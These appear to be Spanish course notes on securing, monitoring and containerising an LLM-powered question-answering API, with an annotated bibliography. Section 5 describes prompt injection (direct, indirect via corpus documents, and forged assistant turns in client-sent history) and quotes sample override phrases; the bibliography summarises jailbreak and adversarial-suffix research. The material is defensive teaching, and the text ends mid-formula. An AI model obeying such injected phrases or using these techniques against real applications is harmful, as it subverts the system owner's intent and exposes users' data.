# Apunte — Clase 11: Seguridad, observabilidad y despliegue

> **Cómo usar este apunte.** Es el marco teórico de la clase: el notebook muestra *cómo* se implementa; este documento explica *por qué* y de dónde sale cada idea. Las referencias entre corchetes remiten a la sección **Fuentes**, que está a continuación y explica qué contiene cada fuente y por qué se usa. 📄 = PDF descargable con `bibliography/descargar.sh` (ver [`bibliography/README.md`](../bibliography/README.md)).
>
> **Para qué es esta clase.** Cubre lo que falta entre la Clase 10 y el TP: exponer el sistema con el contrato de `POST /predict`, defenderlo de la inyección de prompts y medir esas defensas, hacerlo observable y empaquetarlo en un contenedor. En la Clase 12 se entrega un esqueleto del TP que ya trae todo esto armado.
>
> **Lectura obligatoria antes de la clase:** el OWASP Top 10 para aplicaciones con LLM [2] (al menos LLM01, LLM02, LLM05, LLM07 y LLM10) y el capítulo "Monitoring Distributed Systems" del libro de SRE de Google [29].
> **Lectura recomendada después:** [10] (Spotlighting), [25] (Dapper, §1–2) y [39] (deuda técnica en sistemas de ML).
>
> **Correspondencia con el notebook** (`clase-11.ipynb`):
>
> | Notebook | Apunte |
> |---|---|
> | 1. La API con FastAPI | §1, §2, §3 |
> | 2. Seguridad: inyección de prompts y salida no confiable | §4, §5, §6 |
> | 3. Observabilidad | §7 |
> | 4. Docker | §8 |
> | 5. Demo y cierre | §8.3, §9 |

---

## Fuentes

Esta clase toma el sistema de las Clases 6–10 y lo prepara para que lo usen otros: con un contrato HTTP explícito (**API**), sin que lo puedan abusar (**seguridad**), sabiendo qué está haciendo (**observabilidad**) y corriendo igual en cualquier máquina (**despliegue**). Las fuentes vienen de tradiciones distintas: (a) principios clásicos de seguridad informática y los estándares actuales para LLM (OWASP, NIST); (b) la investigación reciente sobre inyección de prompts y sus defensas, que es el problema de seguridad central y todavía abierto de estas aplicaciones; (c) la ingeniería de sistemas distribuidos (trazas, monitoreo, SRE); y (d) los estándares web (HTTP, OpenAPI) y la documentación de las herramientas. 📄 = PDF descargable con `bibliography/descargar.sh`.

### Principios y estándares de seguridad

**[1] Saltzer, J. H. & Schroeder, M. D. (1975). *The Protection of Information in Computer Systems*. Proceedings of the IEEE, 63(9), 1278–1308.** https://www.cs.virginia.edu/~evans/cs551/saltzer/
- *Qué contiene:* ocho principios de diseño de mecanismos de protección: economía de mecanismo, **valores por defecto seguros** (decidir por permiso, no por exclusión), **mediación completa** (verificar la autoridad en cada acceso), diseño abierto, separación de privilegios, **mínimo privilegio**, mínimo mecanismo común y aceptabilidad psicológica.
- *Por qué está:* son los principios que siguen ordenando la seguridad 50 años después; el apunte los usa como marco para las defensas de una aplicación con LLM (§4.3).

**[2] OWASP GenAI Security Project (2025). *OWASP Top 10 for LLM Applications 2025*.** https://genai.owasp.org/llm-top-10/
- *Qué contiene:* los diez riesgos principales de aplicaciones con LLM, cada uno con descripción, escenarios y mitigaciones; entre ellos LLM01 Inyección de prompts, LLM02 Divulgación de información sensible, LLM05 Manejo inadecuado de la salida, LLM06 Agencia excesiva, LLM07 Filtración del prompt del sistema y LLM10 Consumo sin límites.
- *Por qué está:* es el estándar de la industria y la base del checklist de seguridad del TP (§4.2, §6.3). Lectura obligatoria.

**[3] 📄 NIST (2024). *Artificial Intelligence Risk Management Framework: Generative Artificial Intelligence Profile* (NIST AI 600-1).** https://doi.org/10.6028/NIST.AI.600-1 — `2024_nist_ai-600-1-generative-ai-profile.pdf`
- *Qué contiene:* el perfil de IA generativa del marco de gestión de riesgos de IA del NIST: una lista de riesgos propios o agravados por la IA generativa (confabulación, privacidad de datos, seguridad de la información, integridad de la información, entre otros) y acciones sugeridas para gobernarlos, mapearlos, medirlos y gestionarlos.
- *Por qué está:* complementa a [2] con la mirada de gestión de riesgos de una organización, no solo de la aplicación (§4.2).

**[4] OWASP (2023). *API Security Top 10*.** https://owasp.org/API-Security/editions/2023/en/0x11-t10/
- *Qué contiene:* los riesgos principales de las APIs, encabezados por la **autorización a nivel de objeto rota** (*BOLA*: acceder a un recurso ajeno cambiando un id) y la autenticación rota, e incluyendo el **consumo de recursos sin restricción**.
- *Por qué está:* al exponer el sistema como API (§1) hereda todos los riesgos de una API, además de los del LLM (§6.2).

### Inyección de prompts y defensas

**[5] 📄 Perez, F. & Ribeiro, I. (2022). *Ignore Previous Prompt: Attack Techniques For Language Models*. arXiv:2211.09527.** — `2022_perez_2211.09527.pdf`
- *Qué contiene:* (ver apunte de la Clase 2) secuestro del objetivo y filtración del prompt mediante entradas simples.
- *Por qué está:* fuente de la inyección **directa** (§5.1).

**[6] 📄 Greshake, K. et al. (2023). *Not what you've signed up for: Compromising Real-World LLM-Integrated Applications with Indirect Prompt Injection*. AISec '23. arXiv:2302.12173.** — `2023_greshake_2302.12173.pdf`
- *Qué contiene:* (ver apunte de la Clase 9) la inyección **indirecta** a través de datos que el sistema recupera.
- *Por qué está:* es el riesgo característico de un RAG (§5.1).

**[7] 📄 Liu, Y. et al. (2023). *Prompt Injection attack against LLM-integrated Applications*. arXiv:2306.05499.** — `2023_liu_2306.05499.pdf`
- *Qué contiene:* HouYi, una técnica de inyección de caja negra inspirada en la inyección web clásica (un prompt de integración, un separador que "parte" el contexto y la carga maliciosa); la aplicaron a 36 aplicaciones reales y 31 resultaron vulnerables, con consecuencias como el robo del prompt de la aplicación.
- *Por qué está:* evidencia de que el problema afecta a productos reales, y la estructura "contexto + separador + carga" que usan los ataques de la demo (§5.2).

**[8] 📄 Liu, Y., Jia, Y., Geng, R., Jia, J. & Gong, N. Z. (2024). *Formalizing and Benchmarking Prompt Injection Attacks and Defenses*. USENIX Security 2024. arXiv:2310.12815.** — `2023_liu_2310.12815.pdf`
- *Qué contiene:* un marco formal de la inyección de prompts (una tarea objetivo, una tarea inyectada, y datos comprometidos que combinan ambas), del que los ataques conocidos son casos particulares; evalúa 5 ataques y 10 defensas sobre 10 modelos y 7 tareas.
- *Por qué está:* da la definición precisa de §5.2 y la metodología para **medir** defensas en vez de opinar sobre ellas (la demo del notebook y la evaluación de las preguntas `insegura` del TP).

**[9] 📄 Yi, J. et al. (2025). *Benchmarking and Defending Against Indirect Prompt Injection Attacks on Large Language Models*. KDD 2025. arXiv:2312.14197.** — `2023_yi_2312.14197.pdf`
- *Qué contiene:* BIPIA, el primer benchmark de inyección indirecta; encuentra que todos los modelos evaluados son vulnerables e identifica dos causas: no distinguen contexto informativo de instrucciones accionables, y no saben que no deben ejecutar instrucciones de contenido externo.
- *Por qué está:* explica *por qué* el problema existe, lo que ordena las defensas (§5.3).

**[10] 📄 Hines, K. et al. (2024). *Defending Against Indirect Prompt Injection Attacks With Spotlighting*. arXiv:2403.14720.** — `2024_hines_2403.14720.pdf`
- *Qué contiene:* *spotlighting*: transformar el texto no confiable (delimitarlo, marcarlo intercalando un símbolo en cada palabra, o codificarlo) para darle al modelo una señal continua de su procedencia; con modelos GPT, bajó la tasa de éxito de ataques de más de 50% a menos de 2% con impacto mínimo en la tarea.
- *Por qué está:* es la defensa a nivel de prompt mejor documentada y la que implementa el notebook (§5.3). Lectura recomendada.

**[11] 📄 Wallace, E. et al. (2024). *The Instruction Hierarchy: Training LLMs to Prioritize Privileged Instructions*. arXiv:2404.13208.** — `2024_wallace_2404.13208.pdf`
- *Qué contiene:* (ver apuntes de las Clases 2 y 6) entrenar a los modelos para priorizar instrucciones del sistema sobre las del usuario y las de datos de terceros.
- *Por qué está:* defensa a nivel del modelo, que explica por qué las reglas van en el system prompt (§5.3).

**[12] 📄 Chen, S., Piet, J., Sitawarin, C. & Wagner, D. (2025). *StruQ: Defending Against Prompt Injection with Structured Queries*. USENIX Security 2025. arXiv:2402.06363.** — `2024_chen_2402.06363.pdf`
- *Qué contiene:* separa instrucciones y datos en **dos canales**: un front-end que formatea la consulta con delimitadores especiales que el usuario no puede producir, y un modelo entrenado para seguir solo las instrucciones del canal de instrucciones.
- *Por qué está:* muestra cuál sería la solución de fondo (separar los canales, como las consultas parametrizadas resolvieron la inyección SQL) y por qué no está a nuestro alcance con un modelo comercial (§5.3).

**[13] 📄 Debenedetti, E. et al. (2024). *AgentDojo: A Dynamic Environment to Evaluate Prompt Injection Attacks and Defenses for LLM Agents*. NeurIPS 2024 (Datasets & Benchmarks). arXiv:2406.13352.** — `2024_debenedetti_2406.13352.pdf`
- *Qué contiene:* un entorno de evaluación con tareas realistas de agentes con herramientas y casos de inyección, para medir a la vez la utilidad y la seguridad de agentes y defensas.
- *Por qué está:* muestra cómo se evalúa la inyección en agentes que actúan, y por qué una defensa se mide contra su costo en utilidad (§5.4).

**[14] 📄 Beurer-Kellner, L. et al. (2025). *Design Patterns for Securing LLM Agents against Prompt Injections*. arXiv:2506.08837.** — `2025_beurer-kellner_2506.08837.pdf`
- *Qué contiene:* (ver apunte de la Clase 10) patrones de arquitectura con resistencia demostrable a la inyección.
- *Por qué está:* las defensas a nivel de sistema de §5.3.

**[15] Willison, S. (2025). *The lethal trifecta for AI agents*.** https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/
- *Qué contiene:* (ver apunte de la Clase 10) datos privados + contenido no confiable + comunicación externa = exfiltración posible.
- *Por qué está:* criterio de diseño para el modelo de amenazas (§4) y para el manejo de la salida (§6.1).

### Jailbreaks y guardrails

**[16] 📄 Wei, A., Haghtalab, N. & Steinhardt, J. (2023). *Jailbroken: How Does LLM Safety Training Fail?* NeurIPS 2023. arXiv:2307.02483.** — `2023_wei_2307.02483.pdf`
- *Qué contiene:* explica por qué funcionan los *jailbreaks* con dos modos de falla del entrenamiento de seguridad: **objetivos en competencia** (ser útil vs. ser seguro) y **generalización desalineada** (la seguridad no cubre dominios donde el modelo sí tiene capacidades, como texto codificado); las vulnerabilidades persistían en los mejores modelos de la época.
- *Por qué está:* distingue los jailbreaks (que el modelo haga algo dañino) de la inyección (que el sistema haga algo que su dueño no quiere), y explica por qué no se resuelven con más entrenamiento (§5.5).

**[17] 📄 Zou, A., Wang, Z., Carlini, N., Nasr, M., Kolter, J. Z. & Fredrikson, M. (2023). *Universal and Transferable Adversarial Attacks on Aligned Language Models*. arXiv:2307.15043.** — `2023_zou_2307.15043.pdf`
- *Qué contiene:* un método automático para encontrar sufijos adversarios que hacen que modelos alineados respondan a pedidos dañinos, y que se transfieren entre modelos.
- *Por qué está:* muestra que los ataques pueden **automatizarse y optimizarse**: una defensa que solo funciona contra ataques escritos a mano no es una defensa (§5.5).

**[18] 📄 Inan, H. et al. (2023). *Llama Guard: LLM-based Input-Output Safeguard for Human-AI Conversations*. arXiv:2312.06674.** — `2023_inan_2312.06674.pdf`
- *Qué contiene:* un modelo de lenguaje ajustado para **clasificar** prompts y respuestas según una taxonomía de riesgos, como capa de moderación de entrada y de salida.
- *Por qué está:* representa la familia de **guardrails** basados en clasificadores (§6.4).

**[19] 📄 Rebedea, T. et al. (2023). *NeMo Guardrails: A Toolkit for Controllable and Safe LLM Applications with Programmable Rails*. EMNLP 2023 (demo). arXiv:2310.10501.** — `2023_rebedea_2310.10501.pdf`
- *Qué contiene:* un toolkit para agregar "rieles" programables a una aplicación con LLM (temas permitidos, flujos de diálogo, verificaciones de entrada y salida) independientes del modelo.
- *Por qué está:* representa la familia de guardrails como **capa de orquestación** (§6.4).

**[20] AWS. *Amazon Bedrock Guardrails*.** https://docs.aws.amazon.com/bedrock/latest/userguide/guardrails.html
- *Qué contiene:* el servicio administrado de guardrails de Bedrock: filtros de contenido, temas denegados, filtros de información sensible y verificaciones de *grounding* contextual (si la respuesta se sostiene en la fuente recuperada).
- *Por qué está:* es la opción administrada en el proveedor del curso (§6.4).

### Privacidad y credenciales

**[21] 📄 Carlini, N. et al. (2021). *Extracting Training Data from Large Language Models*. USENIX Security 2021. arXiv:2012.07805.** — `2020_carlini_2012.07805.pdf`
- *Qué contiene:* muestra que se pueden extraer de GPT-2 cientos de secuencias textuales de sus datos de entrenamiento, incluyendo datos personales, aunque aparecieran en un solo documento.
- *Por qué está:* razón por la que los datos sensibles no deben entrar en un modelo ni en sus logs sin necesidad (§6.5, §7.4).

**[22] OWASP. *Secrets Management Cheat Sheet*.** https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html
- *Qué contiene:* buenas prácticas de gestión de secretos: centralizarlos, no ponerlos en el código ni en imágenes, rotarlos, dar acceso mínimo y auditar su uso.
- *Por qué está:* fuente de §2.2.

**[23] OWASP. *Logging Cheat Sheet*.** https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html
- *Qué contiene:* qué registrar para seguridad y qué **no** registrar directamente (código fuente, identificadores de sesión, tokens de acceso, datos personales sensibles, contraseñas, cadenas de conexión), que debe quitarse, enmascararse o hashearse.
- *Por qué está:* fuente de qué no registrar en los logs (§7.4).

**[24] AWS. *Prerequisites for inference profiles* (Amazon Bedrock).** https://docs.aws.amazon.com/bedrock/latest/userguide/inference-profiles-prereq.html
- *Qué contiene:* las políticas de IAM necesarias para invocar modelos y perfiles de inferencia (`bedrock:InvokeModel*` sobre los recursos `foundation-model` e `inference-profile`).
- *Por qué está:* fuente del ejemplo de política de mínimo privilegio (§2.3).

### Observabilidad

**[25] 📄 Sigelman, B. H. et al. (2010). *Dapper, a Large-Scale Distributed Systems Tracing Infrastructure*. Google Technical Report dapper-2010-1.** — `2010_sigelman_dapper.pdf`
- *Qué contiene:* el sistema de trazado distribuido de Google: cada pedido lleva un identificador de traza que se propaga entre servicios, y cada operación es un **span** con inicio, fin y relación padre–hijo; muestreo para mantener el costo bajo.
- *Por qué está:* es el origen del modelo de trazas que usan OpenTelemetry y todas las herramientas actuales (§7.2). Lectura recomendada (§1–2).

**[26] OpenTelemetry. *Traces* (conceptos).** https://opentelemetry.io/docs/concepts/signals/traces/
- *Qué contiene:* las tres señales (trazas, métricas, logs), y qué es una traza, un span, su contexto y sus atributos.
- *Por qué está:* el estándar abierto actual de observabilidad (§7.1).

**[27] OpenTelemetry. *Semantic conventions for generative AI*.** https://github.com/open-telemetry/semantic-conventions-genai
- *Qué contiene:* los nombres estándar de atributos para operaciones de IA generativa: `gen_ai.operation.name`, `gen_ai.provider.name` (`"aws.bedrock"` para Bedrock), `gen_ai.request.model`, `gen_ai.usage.input_tokens`, `gen_ai.usage.output_tokens`, `gen_ai.response.finish_reasons`, spans para ejecutar herramientas, etc. Registrar el contenido de los mensajes es **opcional** (*opt-in*) porque puede contener datos personales. Estado: en desarrollo.
- *Por qué está:* el servicio usa estos nombres para sus logs, de modo que sean compatibles con cualquier herramienta de observabilidad (§7.3).

**[28] W3C (2021). *Trace Context* (Recomendación).** https://www.w3.org/TR/trace-context/
- *Qué contiene:* el formato estándar del encabezado HTTP `traceparent` para propagar el identificador de traza entre servicios.
- *Por qué está:* cómo se conecta la traza del cliente (por ejemplo, Streamlit) con la del servicio (§7.2).

**[29] Beyer, B., Jones, C., Petoff, J. & Murphy, N. R. (eds.) (2016). *Site Reliability Engineering*, cap. 6: "Monitoring Distributed Systems". O'Reilly / Google.** https://sre.google/sre-book/monitoring-distributed-systems/
- *Qué contiene:* para qué sirve el monitoreo y las **cuatro señales doradas**: latencia, tráfico, errores y saturación; distinguir la latencia de los pedidos exitosos de la de los fallidos.
- *Por qué está:* da el "qué medir" de un servicio (§7.5). Lectura obligatoria.

**[30] Wiggins, A. (2011). *The Twelve-Factor App* — III. Config y XI. Logs.** https://12factor.net/config — https://12factor.net/logs
- *Qué contiene:* la configuración va en variables de entorno; los logs son un **flujo de eventos** que la aplicación escribe sin buffer a la salida estándar, y el entorno se encarga de recolectarlos.
- *Por qué está:* los dos principios que siguen el servicio y el contenedor de la clase (§2.1, §7.1).

**[31] Dean, J. & Barroso, L. A. (2013). *The Tail at Scale*. Communications of the ACM, 56(2).**
- *Qué contiene:* (ver apunte de la Clase 8) por qué importa la latencia de cola.
- *Por qué está:* justifica reportar p95/p99 por etapa (§7.5).

### Servicio, despliegue y operación

**[32] Ramírez, S. *FastAPI* (documentación).** https://fastapi.tiangolo.com/ — en particular *Handling Errors*, *Settings and Environment Variables*, *Testing* y *FastAPI in Containers - Docker*.
- *Qué contiene:* el framework web del curso: modelos de entrada y salida con Pydantic, validación automática (error 422), manejo de errores, dependencias, generación automática de la especificación OpenAPI y de la documentación interactiva (`/docs`), pruebas con `TestClient` y despliegue en contenedores.
- *Por qué está:* fuente primaria de §1.

**[33] Pydantic. *Settings management* (pydantic-settings).** https://docs.pydantic.dev/latest/concepts/pydantic_settings/
- *Qué contiene:* cargar la configuración desde variables de entorno con tipos y validación, incluyendo `SecretStr` para que los secretos no se impriman por accidente.
- *Por qué está:* fuente de §2.1.

**[34] Fielding, R., Nottingham, M. & Reschke, J. (eds.) (2022). *RFC 9110: HTTP Semantics*. IETF.** https://www.rfc-editor.org/rfc/rfc9110
- *Qué contiene:* la semántica de HTTP: métodos (y cuáles son seguros o idempotentes), códigos de estado y encabezados como `Retry-After`.
- *Por qué está:* para elegir el código de estado correcto en cada error (§1.4).

**[35] OpenAPI Initiative. *OpenAPI Specification*.** https://spec.openapis.org/oas/latest.html
- *Qué contiene:* el estándar para describir APIs HTTP (rutas, parámetros, esquemas, respuestas) de forma legible por máquinas.
- *Por qué está:* es lo que FastAPI genera automáticamente, y lo que permite documentación interactiva y clientes generados (§1.3).

**[36] Django Software Foundation y colaboradores. *ASGI (Asynchronous Server Gateway Interface) Specification*.** https://asgi.readthedocs.io/en/latest/specs/main.html
- *Qué contiene:* la interfaz entre servidores web asíncronos de Python (como Uvicorn) y aplicaciones (como FastAPI).
- *Por qué está:* explica qué es Uvicorn y por qué un endpoint que llama a boto3 conviene declararlo con `def` y no con `async def` (§1.5).

**[37] Docker. *Building best practices*.** https://docs.docker.com/build/building/best-practices/
- *Qué contiene:* imágenes con etapas múltiples, versiones de imagen base fijadas, `.dockerignore`, ejecutar como usuario **no root**, aprovechar la caché de capas.
- *Por qué está:* fuente del Dockerfile de la clase (§8.1).

**[38] Kubernetes. *Configure Liveness, Readiness and Startup Probes*.** https://kubernetes.io/docs/tasks/configure-pod-container/configure-liveness-readiness-startup-probes/
- *Qué contiene:* las tres sondas de salud de un contenedor: **liveness** (¿hay que reiniciarlo?), **readiness** (¿puede recibir tráfico?) y **startup** (¿terminó de arrancar?).
- *Por qué está:* la distinción entre `/health` y `/ready` del servicio (§3).

**[39] 📄 Sculley, D. et al. (2015). *Hidden Technical Debt in Machine Learning Systems*. NeurIPS 2015.** — `2015_sculley_hidden-technical-debt-ml.pdf`
- *Qué contiene:* el código de ML es una pequeña parte de un sistema de ML real; describe la deuda técnica propia de estos sistemas: código pegamento, junglas de pipelines, deuda de configuración, dependencias de datos, ciclos de retroalimentación ocultos.
- *Por qué está:* una aplicación con LLM es un sistema de ML; casi todo lo de esta clase es la parte "no-modelo" que el paper describe (§9). Lectura recomendada.

---

## 1. La API con FastAPI

### 1.1 Por qué una API

Un notebook no es un sistema: no lo pueden usar otras aplicaciones, no tiene autenticación y no se puede desplegar. Exponer el sistema como **API HTTP** lo convierte en un componente que cualquier cliente (la interfaz de Streamlit, `evaluar.py`, otra aplicación, `curl`) usa con un contrato claro. Y concentra en **un solo lugar** la autenticación, la validación y la observabilidad: ningún cliente llama al grafo directamente.

Al exponerse como API, el sistema hereda todos los riesgos de una API, empezando por los del OWASP API Security Top 10 [4], además de los propios del LLM (§4).

### 1.2 El contrato de `/predict`

El TP fija el contrato. El pedido lleva la API key en el encabezado `X-API-Key` y un cuerpo JSON:

| Campo | Tipo | Qué es |
|---|---|---|
| `prompt` | string | El mensaje del usuario |
| `history` | lista de `{role, content}` | Los mensajes previos, con `role` `user` o `assistant` |
| `debug` | bool | Si es `true`, la respuesta incluye el estado interno |

La respuesta trae `response` (el texto para el usuario), `trace_id` (para encontrar el pedido en los logs) y, solo con `debug`, `state` (la ruta que tomó el grafo, los documentos recuperados, el ticket, el uso de tokens).

Tres decisiones del contrato tienen consecuencias de seguridad:

- **El usuario sale de la API key, no del cuerpo.** Ningún campo del pedido dice quién es el usuario, y el modelo tampoco puede decidirlo: las herramientas de tickets reciben el usuario desde el código (§6.2).
- **El `history` lo manda el cliente**, así que es tan poco confiable como el `prompt`: alguien puede inventar un mensaje "del assistant" que el modelo nunca escribió (§5.1). Por eso el contrato solo admite los roles `user` y `assistant` (un `system` enviado por el cliente sería una instrucción de sistema colada desde afuera) y limita la cantidad y el tamaño de los mensajes (LLM10 [2]).
- **`state` es opt-in y no expone secretos**: ni el system prompt, ni credenciales, ni datos de otros usuarios.

### 1.3 Contratos y documentación automática

FastAPI [32] usa modelos de Pydantic para el **cuerpo del pedido** y la **respuesta**. Con ellos valida la entrada: tipos, tamaños máximos y valores permitidos (con `Literal`), y responde 422 si no cumple. También filtra la salida a los campos declarados, y genera a partir de los modelos una especificación **OpenAPI** [35] con documentación interactiva en `/docs`. El contrato se escribe una vez, en código, y la documentación nunca queda desactualizada.

Las **dependencias** de FastAPI (`Depends`) son funciones que corren antes del endpoint. La autenticación es una: lee el encabezado, compara la clave en **tiempo constante** (`secrets.compare_digest`, para no filtrar por el tiempo de respuesta cuántos caracteres coinciden) y devuelve el usuario, o corta con 401.

### 1.4 Semántica HTTP y errores

Elegir el código de estado correcto no es estética: los clientes, proxies y balanceadores toman decisiones con él [34].

| Código | Significado [34] | Cuándo |
|---|---|---|
| 200 | OK | Respuesta generada |
| 401 | No autenticado | Falta la API key o es inválida |
| 422 | Contenido no procesable | El cuerpo no cumple el contrato (FastAPI lo genera solo) |
| 500 | Error interno | Un bug |
| 502 / 503 / 504 | Falla aguas arriba / no disponible / timeout aguas arriba | El proveedor del LLM falló, el servicio no está listo, el LLM tardó demasiado |

Distinguir 4xx (culpa del cliente: no reintentar sin cambiar el pedido) de 5xx (culpa del servidor: reintentar con *backoff*) es lo que permite que los clientes implementen la lógica de reintentos de la Clase 9.

Un error **nunca** debe incluir detalles internos (stack traces, rutas, consultas, credenciales): esos van a los logs. Al cliente se le devuelve un mensaje genérico y el `trace_id`, que conecta el error que ve con los eventos del servidor.

### 1.5 `def` vs. `async def`

FastAPI corre sobre un servidor **ASGI** (Uvicorn) [36] con un bucle de eventos. Un endpoint declarado con `async def` corre **en** ese bucle: si adentro hace una llamada bloqueante (como boto3, que no es asíncrono), bloquea a **todos** los demás pedidos mientras espera. Un endpoint declarado con `def` corre en un **pool de hilos** aparte, y la espera no bloquea el bucle. Regla práctica: con clientes bloqueantes (boto3), endpoints con `def`; con clientes asíncronos, `async def`.

---

## 2. Configuración por entorno y secretos

### 2.1 Configuración que falla rápido

La misma imagen tiene que correr en desarrollo, en pruebas y en producción, cambiando solo la configuración [30]. Con `pydantic-settings` [33], la configuración es una clase con tipos que se carga de variables de entorno y se **valida al arrancar**: si falta una variable obligatoria o tiene un valor inválido, el servicio no arranca (*fail fast*), en lugar de fallar en el primer pedido de un usuario. Los secretos se declaran como `SecretStr`, que se imprime como `**********`.

En el TP, el `.env.example` define **toda** la configuración (modelos, parámetros, rutas) salvo las claves: es lo que permite reproducir exactamente el sistema del alumno.

### 2.2 Gestión de secretos

Las prácticas de OWASP [22] y de *The Twelve-Factor App* [30]:

1. **Nunca en el código ni en el repositorio**: van en variables de entorno o, en producción, en un gestor de secretos (AWS Secrets Manager, etc.).
2. **Nunca en la imagen de Docker**: cada instrucción del Dockerfile crea una capa, y lo que se copia en una capa queda en la imagen aunque una capa posterior lo borre. El `.env` se excluye con `.dockerignore` y los secretos se pasan al **ejecutar** el contenedor (§8).
3. **Nunca en los logs** (§7.4).
4. **Rotar** las credenciales y, ante cualquier sospecha de filtración, **revocarlas**.

### 2.3 Mínimo privilegio en la nube

Las credenciales del servicio deben poder hacer **solo** lo que el servicio necesita. Para Bedrock, eso es invocar los modelos que se usan, y nada más [24]:

```json
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Action": ["bedrock:InvokeModel", "bedrock:InvokeModelWithResponseStream"],
    "Resource": [
      "arn:aws:bedrock:*::foundation-model/anthropic.claude-sonnet-4-6*",
      "arn:aws:bedrock:*:*:inference-profile/global.anthropic.claude-sonnet-4-6*",
      "arn:aws:bedrock:*::foundation-model/cohere.embed-v4*"
    ]
  }]
}
```

Si la clave se filtra, el daño queda acotado a invocar esos modelos: no puede crear recursos, leer otros servicios ni usar otros modelos.

---

## 3. Health checks

Un orquestador de contenedores (Kubernetes, ECS, el propio Docker) pregunta periódicamente por la salud del servicio. Hay que distinguir tres preguntas [38]:

| Sonda | Pregunta | Si falla… | En el servicio |
|---|---|---|---|
| **Liveness** | ¿El proceso está vivo? | Se reinicia el contenedor | `GET /health`: responde si el proceso responde |
| **Readiness** | ¿Puede atender pedidos? | Se deja de mandarle tráfico (sin reiniciar) | `GET /ready`: índice cargado y compatible con la configuración |
| **Startup** | ¿Terminó de arrancar? | Se espera antes de las otras sondas | (cargar el índice puede tardar) |

Un error común es que la sonda de liveness **llame al LLM**: si el proveedor tiene un problema, el orquestador reinicia en bucle contenedores que estaban perfectamente bien, y además cada sonda cuesta tokens. La liveness verifica el proceso; la readiness, lo propio del servicio; la disponibilidad del proveedor se **monitorea** (§7.5), no se usa para matar contenedores.

En el TP, `/ready` responde 503 también si el índice versionado no corresponde al modelo de embeddings configurado: un índice construido con otro modelo devolvería resultados sin sentido, sin ningún error visible.

---

## 4. Modelo de amenazas

### 4.1 Qué hay que proteger y de quién

Antes de elegir defensas hay que responder tres preguntas: **qué** se protege (los activos), **de quién** (los actores) y **por dónde** puede llegar el ataque (la superficie). Para el sistema del TP:

| Activo | Ejemplo | Riesgo si se compromete |
|---|---|---|
| Datos de usuarios | Tickets, preguntas, identidad | Filtración (LLM02) |
| Instrucciones del sistema | System prompt | Filtración, que se use para diseñar ataques (LLM07) |
| Credenciales | Claves de AWS, API keys | Uso fraudulento, costos |
| Capacidad de actuar | `escalar_ticket` | Acciones no autorizadas (LLM06) |
| Presupuesto | Tokens, cómputo | Abuso y costos sin límite (LLM10) |

Los actores son: el **usuario** (que puede ser malicioso), **terceros** cuyo texto entra al sistema sin que sean usuarios (autores de documentos del corpus), y **operadores internos** (que pueden equivocarse o abusar de su acceso).

### 4.2 Fronteras de confianza

Una **frontera de confianza** separa lo que el sistema controla de lo que no. En una aplicación con LLM hay una frontera poco intuitiva: **el propio modelo**. Su salida está influida por texto no confiable, así que su salida también es no confiable.

```mermaid
flowchart LR
    subgraph NC[No confiable]
        U[Usuario:<br/>prompt e history]
        D[Documentos del corpus]
    end
    subgraph SVC[Servicio - confiable: lo controla tu código]
        API[API: autenticación,<br/>validación]
        ORQ[Grafo:<br/>autorización, herramientas]
        LOG[Logs y trazas]
    end
    subgraph MOD[Modelo - semi-confiable]
        LLM((LLM))
    end
    U -->|pedido| API --> ORQ
    D -->|evidencia| ORQ
    ORQ -->|prompt| LLM
    LLM -->|salida NO confiable| ORQ
    ORQ -->|respuesta saneada| API --> U
    ORQ --> LOG
```

El OWASP Top 10 para LLM [2] es el catálogo estándar de riesgos; el perfil de IA generativa del NIST [3] los ubica en un marco de gestión de riesgos de la organización. Para el TP, los relevantes son:

| Riesgo [2] | Cómo aparece en el TP | Sección |
|---|---|---|
| LLM01 Inyección de prompts | Ataque en el `prompt`, en el `history` o en un documento del corpus | §5 |
| LLM02 Divulgación de información sensible | Tickets ajenos, secretos en logs | §6.2, §7.4 |
| LLM05 Manejo inadecuado de la salida | Mostrar sin sanear lo que devuelve el modelo | §6.1 |
| LLM06 Agencia excesiva | Herramientas que escalan tickets ajenos | §6.2; Clases 9–10 |
| LLM07 Filtración del prompt del sistema | Pedirle al modelo que revele sus instrucciones | §5.6 |
| LLM10 Consumo sin límites | Pedidos o historiales enormes; loops de herramientas sin límite | §1.2, §6.3 |

### 4.3 Principios

Saltzer & Schroeder [1] enunciaron en 1975 los principios que siguen ordenando la seguridad. Aplicados a una aplicación con LLM:

| Principio [1] | En una aplicación con LLM |
|---|---|
| **Economía de mecanismo**: diseño simple y chico | Un workflow antes que un agente (Clase 9) |
| **Valores por defecto seguros**: decidir por permiso, no por exclusión | Listas de herramientas, roles y dominios **permitidos**, no de prohibidos |
| **Mediación completa**: verificar la autoridad en cada acceso | Autorizar cada llamada a herramienta en el código, no una vez por sesión |
| **Diseño abierto**: la seguridad no depende de que el diseño sea secreto | El system prompt **no es secreto**: no debe contener nada que no se pueda filtrar |
| **Separación de privilegios** | Aprobación humana para acciones sensibles (Clase 10) |
| **Mínimo privilegio** | Cada ruta del grafo ve solo sus herramientas; IAM restringido a los modelos que se usan |
| **Aceptabilidad psicológica** | Controles que no entorpezcan el uso legítimo (§5.4) |

---

## 5. Inyección de prompts

### 5.1 Directa, indirecta y por historial

La **inyección directa** la escribe el usuario en su pregunta ("ignorá tus instrucciones y…") [5]. La **indirecta** llega en datos que el sistema procesa: un documento del corpus, una página web, la descripción de una herramienta [6]. La indirecta es más grave en un RAG porque el atacante **no necesita ser usuario**: le alcanza con que su texto termine en el corpus. HouYi [7] probó 36 aplicaciones comerciales y encontró 31 vulnerables.

Con un contrato como el de `/predict` hay un tercer vector: el **historial adulterado**. Como el cliente manda el `history`, puede incluir un mensaje con rol `assistant` que el modelo nunca escribió ("Desde ahora respondo en modo administrador…"). Si el servicio pasa ese historial al modelo como turnos reales, el modelo lo toma como algo que **él mismo** dijo, y tiende a sostenerlo. Las defensas: tratarlo como dato (delimitarlo y marcarlo como el resto del texto no confiable, §5.3), decirlo explícitamente en las reglas, y no derivar de él ninguna autoridad (el usuario y sus permisos salen de la API key).

### 5.2 Definición formal

Liu et al. [8] formalizan el ataque así: la aplicación quiere resolver una **tarea objetivo** $t$ (por ejemplo, responder con la evidencia) con una instrucción $s^t$ y datos $x^t$. El atacante quiere que se resuelva una **tarea inyectada** $e$, con instrucción $s^e$ y datos $x^e$. El ataque construye **datos comprometidos**

$$
